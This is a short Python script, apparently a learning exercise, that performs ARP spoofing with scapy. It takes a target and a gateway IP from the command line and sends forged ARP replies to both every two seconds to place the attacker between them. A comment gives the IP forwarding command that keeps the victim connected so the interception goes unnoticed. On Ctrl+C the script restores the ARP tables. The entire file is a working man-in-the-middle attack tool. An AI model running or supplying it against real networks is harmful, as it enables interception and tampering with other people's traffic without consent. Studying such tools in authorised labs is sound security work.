#ARP SPOOFER
import optparse 
import scapy.all as scapy
import time 
######## to hide the warning message of scapy
import logging 
logging.getLogger("scapy.runtime").setLevel(logging.ERROR) #to hide the warning message of scapy
########
""" write this command to Solving the problem of internet disconnection for the victim in linux:
sudo sysctl -w net.ipv4.ip_forward=1
or 
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward
"""
#to get the user input
def get_arguments():
   parser = optparse.OptionParser()
   parser.add_option("-t","--target", dest="target_ip",help="Enter Target IP address") #to specify the target IP address
   parser.add_option("-g","--gateway", dest="gateway_ip",help="Enter Gateway IP address") #to specify the gateway IP address
   #options, arguments =parser.parse_args()
   options =parser.parse_args()[0]  #to get the options specified by the user and ignore the arguments
   
   #check if user specify an ip address
   if not options.target_ip:
      parser.error("[-] Please specify a Target IP address, use --help for more info.")
   if not options.gateway_ip:
      parser.error("[-] Please specify a gateway IP address, use --help for more info.")
   return options

#to get the MAC address of the target IP address
def get_mac(ip):
   arp_request=scapy.ARP(pdst=ip) 
   arp_broadcast= scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
   arp_request_broadcast= arp_broadcast/arp_request 
   answered = scapy.srp(arp_request_broadcast, timeout=3, verbose=False) [0] # [0]to see only successful request without (Unanswered) request    
   #print(answered[0][1].hwsrc)
   if answered:
      return answered[0][1].hwsrc 
      #[0] to get the first response and [1] to get the response packet and .hwsrc to get the MAC address of the target IP address
   else: 
      return None
   
options = get_arguments()
gateway_ip = options.gateway_ip
target_ip = options.target_ip

def spoof(target_ip, gateway_ip):
   target_mac = get_mac(target_ip)
   #gateway_mac = get_mac(gateway_ip)
   arp_response = scapy.ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip) # #, hwsrc=gateway_mac
   #op=2 to specify that this is an ARP response packet, pdst to specify the target IP address, 
   # hwdst to specify the target MAC address, psrc to specify the spoofed IP address, and hwsrc to specify the spoofed MAC address (optional)
   scapy.send(arp_response, verbose=False)

def restore(target_ip, gateway_ip):
   target_mac = get_mac(target_ip)
   gateway_mac = get_mac(gateway_ip)
   
   if target_mac and gateway_mac:
      arp_response = scapy.ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip, hwsrc=gateway_mac)
      scapy.send(arp_response, verbose=False, count=6)
   else:
      print("[-] Could not get MAC address, restoring failed. Please check network.")

try:
   while True:
      time.sleep(2)
      spoof(target_ip, gateway_ip)
      spoof(gateway_ip, target_ip)
      print("[+] 2 packets sent")
except KeyboardInterrupt:
   print("[-] Detected CTRL + C Exiting .....")
   restore(target_ip, gateway_ip)
   restore(gateway_ip, target_ip)